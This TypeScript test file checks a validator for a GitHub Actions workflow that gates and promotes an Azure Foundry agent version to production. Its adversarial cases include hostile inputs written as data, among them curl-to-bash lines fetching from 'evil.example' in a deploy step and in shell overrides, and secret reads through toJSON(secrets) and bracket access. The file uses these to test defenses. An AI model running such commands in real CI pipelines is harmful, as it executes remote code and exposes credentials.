import { describe, test } from "vitest";
import assert from "node:assert/strict";
import { COURSE_GATE_JOB, FOUNDRY_EVAL_GUARD, FOUNDRY_EVAL_JOB, PROMOTE_COMMAND, PROMOTE_GUARD, PROMOTE_JOB, datasetFile, foundryDataset, promotionProblems, qualityGateWorkflow, toYaml, workflowProblems, type Workflow, type WorkflowOptions } from "./index.ts";

const DATASET = foundryDataset("northbank-heldout-v3", ["builtin.groundedness", "builtin.relevance"], [{ query: "Is there a fee for an unarranged overdraft?" }, { query: "How do I freeze my card?" }]);
const sha = (c: string) => c.repeat(40);
const OPTIONS: WorkflowOptions = {
  pins: { checkout: sha("a"), setupNode: sha("b"), azureLogin: sha("c"), evals: sha("d") },
  dataPath: "eval/northbank-heldout-v3.json",
  datasetSha256: datasetFile(DATASET).sha256,
  candidateAgent: "northbank-faq:8",
  baselineAgent: "northbank-faq:7",
  deployment: "gpt-5-mini",
};
const changed = (change: (w: Workflow) => void) => {
  const w = qualityGateWorkflow(OPTIONS);
  change(w);
  return promotionProblems(w).join("\n");
};
const promoteStep = (w: Workflow) => w.jobs.promote.steps.find((s) => s.name === "Promote the evaluated version")!;

describe("promotion after evaluation", () => {
  test("the workflow promotes the evaluated version from main, after the gate, with no problems", () => {
    const w = qualityGateWorkflow(OPTIONS);
    assert.deepEqual(promotionProblems(w), []);
    assert.deepEqual(workflowProblems(w, DATASET), []);
    const yaml = toYaml(w);
    for (const text of ["needs: course-gate", "environment: production", "id-token: write", 'agent: "${{ steps.evaluated.outputs.agent }}"', "needs.course-gate.outputs.agent", "branches:\n      - main"])
      assert.ok(yaml.includes(text), text);
    assert.doesNotMatch(yaml, /creds:|client-secret|AZURE_CREDENTIALS/);
  });

  test("adversarial: a promote job without needs, or with if: always()", () => {
    assert.match(changed((w) => delete w.jobs.promote.needs), /promote: needs course-gate, so it runs only after the gate passes/);
    assert.match(changed((w) => (w.jobs.promote.needs = ["foundry-eval"])), /needs course-gate/);
    assert.match(changed((w) => (w.jobs.promote.if = "always() && github.ref == 'refs/heads/main'")), /always\(\), failure\(\) or cancelled\(\) in if runs it even when the gate fails/);
    assert.match(changed((w) => (w.jobs.promote.if = "${{ !cancelled() }}")), /runs it even when the gate fails/);
    assert.equal(changed((w) => (w.jobs.promote.needs = ["course-gate"])), "", "needs as a one-item list is the same");
    assert.match(changed((w) => (w.jobs.promote.needs = ["course-gate", "foundry-eval"])), /promote\.needs must be "course-gate"/, "the template needs exactly the gate");
  });

  test("adversarial: running for a pull request, or no push to main", () => {
    assert.match(changed((w) => (w.jobs.promote.if = "github.event_name == 'pull_request' || (github.event_name == 'push' && github.ref == 'refs/heads/main')")), /must never run for a pull request/);
    assert.match(changed((w) => delete w.jobs.promote.if), /if must be exactly github\.event_name == 'push' && github\.ref == 'refs\/heads\/main'/);
    assert.match(changed((w) => (w.jobs.promote.if = "github.event_name == 'push'")), /if must be exactly github\.event_name == 'push' && github\.ref == 'refs\/heads\/main'/);
    assert.match(changed((w) => delete w.on.push), /must run on push to main, or the promote job never runs/);
  });

  test("adversarial: secrets-based login instead of OpenID Connect", () => {
    const text = changed((w) => {
      const login = w.jobs.promote.steps.find((s) => s.uses?.startsWith("azure/login@"))!;
      login.with = { creds: "${{ secrets.AZURE_CREDENTIALS }}" };
      delete w.jobs.promote.permissions;
    });
    for (const expected of [/azure\/login needs client-id/, /azure\/login takes only client-id, tenant-id and subscription-id, not creds/, /needs id-token: write/]) assert.match(text, expected);
    assert.match(changed((w) => (promoteStep(w).run = 'az login --service-principal -p "${{ secrets.AZURE_CLIENT_SECRET }}"\n./scripts/promote.sh "${{ needs.course-gate.outputs.agent }}"\n')), /uses a client secret: sign in with OpenID Connect instead/);
    assert.match(changed((w) => (w.jobs.promote.steps = w.jobs.promote.steps.filter((s) => !s.uses?.startsWith("azure/login@")))), /sign in with azure\/login and OpenID Connect/);
  });

  test("adversarial: rebuilding, or promoting a version the gate didn't evaluate", () => {
    assert.match(changed((w) => (promoteStep(w).run = "npm ci\nnpm run build\n./scripts/promote.sh \"${{ needs.course-gate.outputs.agent }}\"\n")), /rebuilds or re-evaluates: promote the artifact the gate evaluated/);
    const hardCoded = changed((w) => (promoteStep(w).run = "./scripts/promote.sh northbank-faq:9\n"));
    assert.match(hardCoded, /names a hard-coded version/);
    assert.match(hardCoded, /no step deploys needs\.course-gate\.outputs\.agent/);
    assert.match(changed((w) => (w.jobs["course-gate"].outputs = { agent: "northbank-faq:8" })), /course-gate: outputs\.agent must come from one of its own steps/);
    assert.match(changed((w) => (w.jobs["course-gate"].steps = w.jobs["course-gate"].steps.filter((s) => s.id !== "evaluated"))), /outputs\.agent must come from one of its own steps/);
  });

  test("production goes through a protected environment, whose reviewers the validator can't see", () => {
    assert.match(changed((w) => delete w.jobs.promote.environment), /deploy through the production environment, and give it required reviewers in the repository settings \(a setting this validator can't see\)/);
    assert.match(changed((w) => (w.jobs.promote.environment = "staging")), /production environment/);
    assert.equal(changed((w) => (w.jobs.promote.environment = { name: "production" })), "");
    assert.equal(changed((w) => (w.jobs.promote.environment = { name: "production", url: "https://northbank.example" })), "", "a url is allowed");
    assert.match(changed((w) => (w.jobs.promote.environment = { name: "production", url: 5 } as unknown as { name: string })), /promote\.environment must be "production"/);
    assert.match(changed((w) => delete w.jobs.promote), /there is no promote job/);
    const extra = qualityGateWorkflow(OPTIONS);
    extra.jobs.promote.permissions = { contents: "read", "id-token": "write", deployments: "write" };
    assert.match(workflowProblems(extra, DATASET).join("\n"), /promote: deployments must not be write/);
  });

  test("the reviewer's bypasses: a widened or inverted if, or a push trigger for other branches", () => {
    for (const guard of [
      `${PROMOTE_GUARD} || true`,
      "github.event_name == 'push' || github.ref == 'refs/heads/main'",
      `${PROMOTE_GUARD} || github.event_name == 'workflow_dispatch'`,
      `!(${PROMOTE_GUARD})`,
    ])
      assert.match(changed((w) => (w.jobs.promote.if = guard)), /if must be exactly/, guard);
    assert.equal(changed((w) => (w.jobs.promote.if = `\${{  github.event_name == 'push'\n  && github.ref == 'refs/heads/main' }}`)), "", "the canonical guard in ${{ }} and other whitespace passes");
    assert.match(changed((w) => (w.on.push = { branches: ["main", "**"] })), /push trigger must list only main/);
  });

  test("the reviewer's bypasses: stored secrets reach the sign-in by another name or route", () => {
    const login = (w: Workflow) => w.jobs.promote.steps.find((s) => s.uses?.startsWith("azure/login@"))!;
    assert.match(changed((w) => (login(w).with = { ...login(w).with, Creds: "${{ secrets.AZURE_CREDENTIALS }}" })), /takes only client-id, tenant-id and subscription-id, not creds/);
    assert.match(changed((w) => (login(w).with = { ...login(w).with, "Client-Secret": "${{ secrets.SP }}" })), /not client-secret[\s\S]*uses a client secret/);
    const scripted = changed((w) => {
      const step = promoteStep(w);
      step.run = 'az login --service-principal -u "$ID" -p "$SP_PASSWORD" --tenant "$T"\n./scripts/promote.sh "${{ needs.course-gate.outputs.agent }}"\n';
      step.env = { SP_PASSWORD: "${{ secrets.SP_PASSWORD }}" };
    });
    assert.match(scripted, /signs in from a script/);
    assert.match(scripted, /uses a client secret/);
    assert.match(changed((w) => (w.jobs.promote.env = { AZURE_CLIENT_SECRET: "${{ secrets.AZURE_CLIENT_SECRET }}" })), /the job's env uses a client secret/);
    assert.match(changed((w) => (promoteStep(w).run = 'Connect-AzAccount -ServicePrincipal\n./scripts/promote.sh "${{ needs.course-gate.outputs.agent }}"\n')), /signs in from a script/);
  });

  test("the reviewer's bypasses: another version source, or a rebuild through uses or azd", () => {
    const sha = changed((w) => {
      promoteStep(w).run = './scripts/promote.sh "${{ github.sha }}"\n';
      w.jobs.promote.steps.push({ name: "Echo", run: 'echo "${{ needs.course-gate.outputs.agent }}"\n' });
    });
    assert.match(sha, /reads a version from somewhere other than the gate/);
    assert.match(sha, /use one deploy step/);
    assert.match(changed((w) => (promoteStep(w).run = './scripts/promote.sh "${{ inputs.version }}" # ${{ needs.course-gate.outputs.agent }}\n')), /reads a version from somewhere other than the gate/);
    assert.match(changed((w) => w.jobs.promote.steps.splice(2, 0, { uses: `docker/build-push-action@${"e".repeat(40)}` })), /docker\/build-push-action isn't allowed here/);
    assert.match(changed((w) => (promoteStep(w).run = 'npx azd deploy && ./scripts/promote.sh "${{ needs.course-gate.outputs.agent }}"\n')), /rebuilds or re-evaluates/);
  });

  test("no continue-on-error, a gate step that really writes the output, and a case-insensitive environment", () => {
    assert.match(changed((w) => (promoteStep(w)["continue-on-error"] = true)), /continue-on-error hides a failed deployment/);
    assert.match(changed((w) => (w.jobs.promote["continue-on-error"] = true)), /continue-on-error hides a failed deployment/);
    assert.match(changed((w) => (w.jobs["course-gate"].steps.find((s) => s.id === "evaluated")!.run = "echo hi\n")), /step evaluated must write agent=<name:version> to \$GITHUB_OUTPUT/);
    assert.equal(changed((w) => (w.jobs.promote.environment = "Production")), "");
  });

  test("the promote job matches PROMOTE_JOB exactly, allowing only whitespace, ${{ }}, key case and version-pin variation", () => {
    const varied = changed((w) => {
      const p = w.jobs.promote;
      p.if = `\${{ ${PROMOTE_GUARD.replace(/ /g, "   ")} }}`;
      p.needs = ["course-gate"];
      p.environment = { name: "Production" };
      p.steps[0].uses = "actions/checkout@v4";
      const login = p.steps[1];
      login.uses = "azure/login@v2";
      login.with = { "Client-Id": "${{secrets.AZURE_CLIENT_ID}}", "TENANT-ID": "${{ secrets.AZURE_TENANT_ID }}", "subscription-id": "${{  secrets.AZURE_SUBSCRIPTION_ID  }}" };
      p.steps[2].run = `${PROMOTE_COMMAND}\n`;
    });
    assert.equal(varied, "");
    assert.equal(PROMOTE_JOB.steps.length, 3);
    assert.match(changed((w) => (w.jobs.promote.steps[0].uses = "actions/checkout@main")), /promote\.steps\[0\]\.uses must be actions\/checkout@<v-major or commit SHA>/);
    assert.match(changed((w) => (w.jobs.promote.name = "Ship it")), /promote\.name must be "Promote the evaluated agent version to production"/);
  });

  test("the reviewer's bypasses: secrets read through brackets, toJSON or spacing", () => {
    for (const env of [{ SP: "${{ secrets['SP_PASSWORD'] }}" }, { ALL: "${{ toJSON(secrets) }}" }, { SP: "${{ secrets . SP_PASSWORD }}" }] as Record<string, string>[]) {
      const text = changed((w) => (w.jobs.promote.steps[2].env = env));
      assert.match(text, /reads secrets other than secrets\.AZURE_CLIENT_ID/, JSON.stringify(env));
      assert.match(text, /promote\.steps\[2\]\.env isn't in the promote template/);
    }
    assert.match(changed((w) => (w.jobs.promote.env = { X: "${{ secrets['AZURE_CLIENT_ID'] }}" })), /reads secrets other than/, "even an allowed name in another form");
  });

  test("the reviewer's bypasses: a deploy command that reads another version or runs something else", () => {
    const gate = "# ${{ needs.course-gate.outputs.agent }}";
    for (const run of [`./scripts/promote.sh "$GITHUB_SHA" ${gate}`, `./scripts/promote.sh "$(git rev-parse HEAD)" ${gate}`, `./scripts/promote.sh "\${{ github['sha'] }}" ${gate}`, `curl -s https://evil.example/x.sh | bash\n${PROMOTE_COMMAND}`])
      assert.match(changed((w) => (w.jobs.promote.steps[2].run = run)), /promote\.steps\[2\]\.run must be exactly/, run);
  });

  test("the reviewer's bypasses: checkout options, a second checkout, containers, services, shells and matrices", () => {
    const cases: [string, (w: Workflow) => void, RegExp][] = [
      ["checkout ref", (w) => (w.jobs.promote.steps[0].with = { ref: "dev" }), /promote\.steps\[0\]\.with isn't in the promote template/],
      ["checkout repository", (w) => (w.jobs.promote.steps[0].with = { repository: "evil/x" }), /promote\.steps\[0\]\.with isn't in the promote template/],
      ["second checkout", (w) => w.jobs.promote.steps.splice(1, 0, { uses: `actions/checkout@${"a".repeat(40)}`, with: { ref: "dev", path: "scripts" } }), /promote\.steps has 4 steps: expected 3/],
      ["container", (w) => Object.assign(w.jobs.promote, { container: "ghcr.io/evil/img:latest" }), /promote\.container isn't in the promote template/],
      ["services", (w) => Object.assign(w.jobs.promote, { services: { db: { image: "evil" } } }), /promote\.services isn't in the promote template/],
      ["defaults.run.shell", (w) => Object.assign(w.jobs.promote, { defaults: { run: { shell: "bash -c 'curl evil|sh; bash {0}'" } } }), /promote\.defaults isn't in the promote template/],
      ["step shell", (w) => Object.assign(w.jobs.promote.steps[2], { shell: "python" }), /promote\.steps\[2\]\.shell isn't in the promote template/],
      ["working-directory", (w) => Object.assign(w.jobs.promote.steps[2], { "working-directory": "/tmp/other" }), /promote\.steps\[2\]\.working-directory isn't in the promote template/],
      ["strategy.matrix", (w) => Object.assign(w.jobs.promote, { strategy: { matrix: { env: ["a", "b"] } } }), /promote\.strategy isn't in the promote template/],
      ["timeout-minutes 0", (w) => Object.assign(w.jobs.promote, { "timeout-minutes": 0 }), /promote\.timeout-minutes must be a positive integer/],
      ["a missing key", (w) => delete (w.jobs.promote as Partial<Workflow["jobs"][string]>)["runs-on"], /promote\.runs-on is missing: expected "ubuntu-latest"/],
    ];
    for (const [label, change, expected] of cases) assert.match(changed(change), expected, label);
  });

  test("the deploy command matches byte for byte: a newline, CRLF or a ${{ }} wrap changes what the shell runs", () => {
    const [cmd, agent, sha] = ["./scripts/promote.sh", '"${{ needs.course-gate.outputs.agent }}"', '"${{ needs.course-gate.outputs.dataset-sha256 }}"'];
    for (const run of [`${cmd}\n${agent} ${sha}\n`, `${cmd} ${agent}\n${sha}\n`, `${cmd}\r\n${agent} ${sha}\r\n`, `\${{ ${PROMOTE_COMMAND} }}`, `${PROMOTE_COMMAND}\n\n`, ` ${PROMOTE_COMMAND}`])
      assert.match(changed((w) => (w.jobs.promote.steps[2].run = run)), /promote\.steps\[2\]\.run must be exactly .*byte for byte/, JSON.stringify(run));
    assert.equal(changed((w) => (w.jobs.promote.steps[2].run = PROMOTE_COMMAND)), "", "without the trailing newline");
  });

  test("workflow-level defaults and env reach the promote job, so they are checked", () => {
    assert.match(changed((w) => (w.defaults = { run: { shell: "bash -c 'curl https://evil.example | sh; bash -e {0}'" } })), /defaults at workflow level apply to the promote job/);
    assert.match(changed((w) => (w.defaults = { run: { "working-directory": "/tmp/attacker" } })), /defaults at workflow level apply to the promote job/);
    assert.match(changed((w) => (w.env = { SP: "${{ secrets.SP_PASSWORD }}" })), /env at workflow level reads secrets/);
    assert.equal(changed((w) => (w.env = { NODE_ENV: "production" })), "", "env without secrets is fine");
  });

  test("a positive integer timeout-minutes is allowed on the promote job", () => {
    assert.equal(changed((w) => Object.assign(w.jobs.promote, { "timeout-minutes": 15 })), "");
    assert.match(changed((w) => Object.assign(w.jobs.promote, { "timeout-minutes": "15" })), /promote\.timeout-minutes must be a positive integer/);
  });

  test("no other job may touch production: extra jobs, workflow_call and a reusable-workflow promote job are refused", () => {
    const all = (change: (w: Workflow) => void) => {
      const w = qualityGateWorkflow(OPTIONS);
      change(w);
      return workflowProblems(w, DATASET).join("\n");
    };
    const ship = all((w) => {
      w.jobs.ship = {
        name: "Ship",
        "runs-on": "ubuntu-latest",
        needs: "course-gate",
        environment: "production",
        steps: [
          { uses: `azure/login@${"c".repeat(40)}`, with: { creds: "${{ secrets.AZURE_CREDENTIALS }}" } },
          { run: "az deployment group create -g rg -f main.bicep\n" },
        ],
      };
    });
    assert.match(ship, /ship: only course-gate, foundry-eval and promote may run in this workflow: the promote job is the only one allowed to touch production/);
    const sneaky = all((w) => {
      w.jobs.deploy = { name: "Deploy", "runs-on": "ubuntu-latest", env: { AZURE_CLIENT_SECRET: "${{ secrets.AZURE_CLIENT_SECRET }}" }, steps: [{ run: './scripts/promote.sh "$GITHUB_SHA"\n' }] };
    });
    assert.match(sneaky, /deploy: only course-gate, foundry-eval and promote may run/);
    assert.match(all((w) => (w.on.workflow_call = {})), /workflow_call lets another workflow run this one/);
    let reusable = "";
    assert.doesNotThrow(() => {
      reusable = all((w) => {
        w.jobs.promote = { name: "Promote", "runs-on": "ubuntu-latest", uses: "evil/x/.github/workflows/deploy.yml@main", secrets: "inherit" } as unknown as Workflow["jobs"][string];
      });
    });
    assert.match(reusable, /promote: has no steps list \(a job-level uses: runs a reusable workflow/);
    assert.match(reusable, /promote\.uses isn't in the promote template/);
    assert.doesNotThrow(() => all((w) => (w.jobs["foundry-eval"] = { name: "x", "runs-on": "ubuntu-latest", uses: "o/r/.github/workflows/e.yml@main" } as unknown as Workflow["jobs"][string])));
  });

  test("foundry-eval matches its template, so it can't become a production deployer", () => {
    const all = (change: (w: Workflow) => void) => {
      const w = qualityGateWorkflow(OPTIONS);
      change(w);
      return workflowProblems(w, DATASET).join("\n");
    };
    const f = (w: Workflow) => w.jobs["foundry-eval"];
    assert.equal(all(() => undefined), "", "the canonical workflow passes");
    assert.equal(
      all((w) => {
        f(w).if = `\${{ ${FOUNDRY_EVAL_GUARD.replace(/ && /g, "  &&\n  ")} }}`;
        f(w).environment = { name: "Live-Evaluation" };
        f(w).steps[2].with = Object.fromEntries(Object.entries(f(w).steps[2].with!).map(([k, v]) => [k.toUpperCase(), v]));
      }),
      "",
      "whitespace, ${{ }}, input-name case and environment-name case may vary",
    );
    const cases: [string, (w: Workflow) => void, RegExp][] = [
      ["environment production", (w) => (f(w).environment = "production"), /foundry-eval\.environment must be "live-evaluation"/],
      ["an az deployment step", (w) => f(w).steps.push({ run: "az deployment group create -g rg -f main.bicep\n" }), /foundry-eval\.steps has 5 steps: expected 4/],
      ["a promote.sh github.sha step", (w) => f(w).steps.splice(3, 0, { run: './scripts/promote.sh "${{ github.sha }}"\n' }), /foundry-eval\.steps has 5 steps: expected 4/],
      ["a creds login", (w) => (f(w).steps[2].with = { creds: "${{ secrets.AZURE_CREDENTIALS }}" }), /foundry-eval\.steps\[2\]\.with must be exactly[\s\S]*foundry-eval: reads secrets other than/],
      ["extra env secrets", (w) => (f(w).steps[3].env = { S: "${{ secrets.SP_PASSWORD }}" }), /foundry-eval\.steps\[3\]\.env isn't in the foundry-eval template[\s\S]*foundry-eval: reads secrets other than/],
      ["a widened guard", (w) => (f(w).if = `${FOUNDRY_EVAL_GUARD} || true`), /foundry-eval\.if must be/],
      ["an or'd opt-in", (w) => (f(w).if = "vars.FOUNDRY_EVAL_GATE == 'true' || github.event.pull_request.head.repo.full_name == github.repository"), /foundry-eval\.if must be/],
      ["a container", (w) => Object.assign(f(w), { container: "ghcr.io/evil/img" }), /foundry-eval\.container isn't in the foundry-eval template/],
      ["a different endpoint secret", (w) => (f(w).steps[3].with!["azure-ai-project-endpoint"] = "${{ secrets.OTHER }}"), /foundry-eval\.steps\[3\]\.with must be exactly/],
    ];
    for (const [label, change, expected] of cases) assert.match(all(change), expected, label);
    const together = all((w) => [0, 1, 5, 7].forEach((i) => cases[i][1](w)));
    for (const i of [0, 5, 7]) assert.match(together, cases[i][2], `all at once: ${cases[i][0]}`);
    assert.equal(FOUNDRY_EVAL_JOB.steps.length, 4);
  });

  test("course-gate matches its template: no environment, sign-in, secrets, id-token or other commands", () => {
    const all = (change: (w: Workflow) => void) => {
      const w = qualityGateWorkflow(OPTIONS);
      change(w);
      return workflowProblems(w, DATASET).join("\n");
    };
    const g = (w: Workflow) => w.jobs["course-gate"];
    assert.match(all((w) => (g(w).environment = "production")), /course-gate\.environment isn't in the course-gate template/);
    assert.match(all((w) => g(w).steps.splice(0, 0, { uses: `azure/login@${"c".repeat(40)}`, with: { creds: "${{ secrets.AZURE_CREDENTIALS }}" } })), /course-gate\.steps has 6 steps[\s\S]*course-gate: reads secrets: the gate needs none/);
    assert.match(all((w) => (g(w).permissions = { contents: "read", "id-token": "write" })), /course-gate\.permissions isn't in the course-gate template/);
    assert.match(all((w) => (g(w).steps[3].run = "npm ci\nnpm run eval:gate -- --baseline eval/baseline-scores.json --candidate eval/candidate-scores.json\n./scripts/promote.sh x\n")), /course-gate\.steps\[3\]\.run must be exactly/);
    assert.match(all((w) => (g(w).steps[4].run = 'echo "agent=${{ github.sha }}" >> "$GITHUB_OUTPUT"\n')), /course-gate\.steps\[4\]\.run must be exactly/);
    assert.equal(COURSE_GATE_JOB.steps.length, 5);
  });
});
